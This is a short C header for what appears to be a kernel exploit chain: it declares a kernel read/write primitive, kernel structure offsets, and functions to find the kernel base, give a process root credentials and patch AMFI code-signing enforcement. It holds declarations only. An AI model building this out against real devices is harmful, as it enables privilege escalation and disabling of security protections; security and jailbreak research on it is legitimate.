/* Chain.h — post-primitive logic, platform free. */
#ifndef CHAIN_H
#define CHAIN_H

#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>

struct krw {
    bool (*read)(void *ctx, uint64_t kaddr, void *buf, size_t n);
    bool (*write)(void *ctx, uint64_t kaddr, const void *buf, size_t n);
    void *ctx;
};

struct offsets {
    uint64_t allproc;
    uint64_t cs_enforce;
    uint64_t proc_pid;
    uint64_t proc_ucred;
    uint64_t ucred_uid;
};

#define KTEXT_PAGE 0x4000u

uint64_t ktext_base(const struct krw *k, uint64_t leak, unsigned max_pages);
bool root_creds(const struct krw *k, const struct offsets *o, uint64_t base,
                uint32_t pid, uint64_t *cred_out);
bool amfi_patch(const struct krw *k, const struct offsets *o, uint64_t base);

#endif
